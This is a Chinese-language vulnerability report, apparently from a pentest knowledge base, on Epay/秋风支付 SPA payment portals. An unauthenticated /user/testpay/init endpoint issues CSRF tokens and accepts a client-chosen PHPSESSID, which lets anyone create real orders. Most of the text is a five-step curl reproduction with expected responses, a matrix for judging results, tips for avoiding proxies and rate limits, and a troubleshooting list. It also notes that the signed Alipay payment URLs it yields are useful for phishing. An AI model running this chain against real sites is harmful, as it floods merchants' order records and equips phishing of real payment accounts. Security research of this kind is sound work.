# Epay/秋风支付 SPA：/user/testpay/init 免费发 CSRF 钥匙 + 会话 ID 客户端可指定 → 匿名建出真实订单

> 归类：访问控制/校验门失效（auth-validate control）
> 严重度：high —— 匿名者可无限量往平台订单库写入真实订单，并取得指向真实商户的已签名支付入口
> 边界：**只证明"匿名建单"**。新建单落 status=0，三条只读面均回"未完成支付"，**不主张入账/已支付成立**

## 一句话结论

`/user/testpay` 控制器唯一的门是 `csrf_token`，而这枚 token 由同一控制器、同样零凭据的 `/user/testpay/init` 无条件签发（同时附赠一枚预建 19 位单号）；
并且 `PHPSESSID` 完全由客户端指定、服务端原样采纳不换发。两者拼起来 ⇒ **登录门与 CSRF 门双双失效**，
任何人零成本 `submit` 出真实订单。

## 前置条件

- 目标为 Epay / 彩虹易支付系 **Vue3 SPA 商户端**：`GET /user/` 返回 `<div id="app">` + `/static/assets/index-<hash>.js`。
- **零账号 / 零 Cookie / 零口令 / 零签名**，只需目标可达。
- 通道铁律：`curl -sk --noproxy '*'` 直连。走平台 mitm 代理对本族常见 TLS EOF / CONNECT 502 / 响应体被改写 → 全阴性假结论。
- 桌面 Chrome UA；串行间隔 ≥3s（本族有站点级限流）。
- `X-Requested-With: XMLHttpRequest` / `Referer: https://<host>/user/` / `Origin: https://<host>` 可任意伪造，**不构成任何门槛**（只决定会不会落到 HTML 兜底页）。
- 本族失败恒为 `HTTP 200 + {"code":4xx}`，**不要拿 HTTP 状态码判成败**。

## 复现（5 发闭环）

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-sk --noproxy '*' -m 25 -A "$UA" \
   -H 'X-Requested-With: XMLHttpRequest' \
   -H "Referer: $H/user/" -H "Origin: $H")
```

### S1 · 零凭据领 CSRF 钥匙（主判据）

```bash
curl "${C[@]}" "$H/user/testpay/init" -D s1.hdr -o s1.body -w '\n[%{http_code} %{size_download}B]\n'
```

观测（200 / 280B）：

```
Set-Cookie: PHPSESSID=<32hex>; Max-Age=1440; path=/
{"code":200,"msg":"ok","data":{
  "csrf_token":"<32hex>","trade_no":"<19 位预建单号>","money":1,
  "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],
  "captcha_open":0,"sitename":"..."}}
```

**判据**：零 Cookie 直接拿到 32hex token + 19 位单号，且 `captcha_open=0`（无验证码）。CSRF 钥匙是免费发放的，不是访问控制。

### S2 · 会话 ID 客户端指定且被原样采纳

```bash
curl "${C[@]}" -H 'Cookie: PHPSESSID=11436611436611436611436611436611' \
  "$H/user/testpay/init" -D s2.hdr -o s2.body -w '\n[%{http_code} %{size_download}B]\n'
```

观测（200 / 280B）：

```
Set-Cookie: PHPSESSID=11436611436611436611436611436611   ← 原样回写，未换发
{"code":200,...,"csrf_token":"<另一枚 32hex>","trade_no":"<另一枚 19 位>"}
```

**判据**：`Set-Cookie` 与请求 Cookie 字面完全相同 ⇒ 会话 ID 由客户端控制（会话固定），验证者可预置会话并自行驱动整条链路。

### S3 · 决定性：匿名建单成功

```bash
curl "${C[@]}" -H 'Cookie: PHPSESSID=11436611436611436611436611436611' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'money=0.01&typeid=1&csrf_token=<S2 的 token>' \
  "$H/user/testpay/submit" -w '\n[%{http_code} %{size_download}B]\n'
```

观测（200 / 96B）：

```json
{"code":200,"msg":"ok","data":{"url":"/payment/submit?typeid=1&trade_no=<19 位新单号>"}}
```

**判据**：返回的 `trade_no` 与 init 下发的预建号不同（真建单），且此端点此前恒回 `37B {"code":400,"msg":"CSRF TOKEN ERROR"}`。

### S4 · 阴性对照（缺一不可）

```bash
# 4a 同 sid、去掉 csrf_token
curl "${C[@]}" -H 'Cookie: PHPSESSID=11436611436611436611436611436611' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'money=0.01&typeid=1' \
  "$H/user/testpay/submit"
#   → 200 / 37B {"code":400,"msg":"CSRF TOKEN ERROR"}

# 4b 换全新自造 sid、复用 S2 的有效 token
curl "${C[@]}" -H 'Cookie: PHPSESSID=99999999999999999999999999999999' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'money=0.01&typeid=1&csrf_token=<S2 的 token>' \
  "$H/user/testpay/submit"
#   → 200 / 37B {"code":400,"msg":"CSRF TOKEN ERROR"}
```

**这两条是关键定性**：CSRF 校验**真实生效**且 token 与会话强绑定。缺口不是"没有校验"，而是"校验的钥匙由零凭据接口无限发放"。
若 4a 也能建单 ⇒ 该站根本没有 CSRF，本条结论需改写；若 4b 也能建单 ⇒ token 未绑会话，危害面需上调（可跨会话复用）。

### S5 · 入账判定（阴性，必须写进结论）

```bash
curl "${C[@]}" "$H/user/testpay/success?trade_no=<S3 新单号>"
#   → 200 / 42B  {"code":400,"msg":"订单未完成支付"}
curl "${C[@]}" "$H/paypage/success?trade_no=<S3 新单号>"
#   → 200 / 1325B <h2 class="weui-msg__title">订单未完成支付</h2>
curl "${C[@]}" "$H/payment/check_status?trade_no=<S3 新单号>"
#   → 200 / 29B  {"code":-1,"msg":"未付款"}
```

三条只读面全部阴性 ⇒ **只能主张"匿名建单"，不能主张"已支付/入账"**。

## 判据矩阵（本族速查）

| 观测 | 含义 |
|---|---|
| 200 / 35B `{"code":401,"msg":"login required"}` | 被控制器级登录门拦住 |
| 200 / 35B `{"code":404,"msg":"page not found"}` | 路由/动作不存在（**与 401 等长，必须读 body**） |
| 200 / 37B `{"code":400,"msg":"CSRF TOKEN ERROR"}` | 已越过登录门，卡在 CSRF 校验（= 缺钥匙或钥匙跨会话） |
| 200 / 96B `{"code":200,...,"data":{"url":"/payment/submit?typeid=…&trade_no=…"}}` | **匿名建单成功**（决定性） |
| 200 / 280B 含 `csrf_token` + `trade_no` + `captcha_open` | init 免费发钥匙（入口成立） |
| 200 / 2000B+ HTML | 落到兜底页，多半缺 X-Requested-With 或打错架构，结论作废 |

## 影响

1. **订单库完整性失守**：每次 `init + submit` 零成本产出一单，无需账号、无验证码、无上限，可无限量把垃圾订单灌进商户真实订单表，对账必然断裂。
2. **已签名支付入口外泄面**：`submit` 回吐 `/payment/submit?typeid=N&trade_no=…`。同族已证该路由会用平台 RSA2 私钥为订单**实时签发**支付宝交易表单（真实 `app_id` + 有效 `sign`），即匿名者可批量生成指向真实商户收款账户的"官方"支付请求，具备钓鱼与资金归集价值。
3. **通道与风控配置暴露**：`init` 回吐商户可用支付通道全表与 `captcha_open=0`。
4. **会话可预置**：客户端自造 `PHPSESSID` 被采纳，若与其它脏会话/固定 SID 面叠加可扩大攻击面。

## 常见失败原因（按排查顺序）

1. **走了代理** → TLS EOF / 502 / 响应体被改写，全读成阴性。必须 `--noproxy '*'`。
2. **csrf 跨会话复用** → token 与会话绑定，必须在**同一 sid** 内先 `init` 现取。旧任务的 token 重放必回 37B。
3. **拿 HTTP 状态码或长度当唯一判据** → 本族恒 200，37B/39B/35B 语义完全不同，必须读 body 文本与 `code`。
4. **不带 `X-Requested-With`** → 落到 2020B 级自定义 HTML 404 页，存在性判断全带偏。
5. **用老模板路径** → `/user/ajax.php?act=testpay` 在 SPA 分支回 404，别据此判"目标很严"；真实落库端点是 `/user/testpay/submit`。
6. **把 init 下发的 `trade_no` 当订单号去查支付页** → 那是预建占位号，必须用 `submit` 返回的新号。
7. **看到建单成功就宣称已支付** → 必须做 S5 三面回读；本族默认落 status=0。

## 与既有条目的关系

- `epay-spa-testpay-controller-auth-gap-success-order-oracle`（同目标）：定性 `/user/testpay` 控制器整体未被登录门覆盖，submit 停在 CSRF 层（medium）。**本条补上最后一步**：用免费钥匙把 CSRF 层推穿，得出匿名建单（high），并给出 token↔session 绑定的阴性对照。
- `epay-testpay-submit-money-unvalidated-order-amount`（同目标）：证明 `money` 无服务端校验、金额被签进支付宝表单。本条不重复金额结论，只证"能不能零凭据走到建单"。
- `epay-spa-openid-session-id-fixation-unauth`（同目标）：`/user/openid/{qrcode,getopenid,wechat}` 的会话 ID 双通道可控。本条在 **`/user/testpay/init` 的 PHPSESSID Cookie 通道**上独立复现了同一类会话固定，用于拼装"自造会话 + 现取 token"。
- `epay-wxpay-notify-sign-verified-negative-fe-i6ls`（negative）：伪造到账通知不成立。与本条互补：建单能匿名，改支付态不能。

## 边界声明

- 实发 8 发、串行 ≥3s、零口令尝试、零真实支付、未领取下发物、未查兑换凭证、未枚举单号区间。
- 未主张：服务器权限、数据库权限、后台会话、已支付/入账。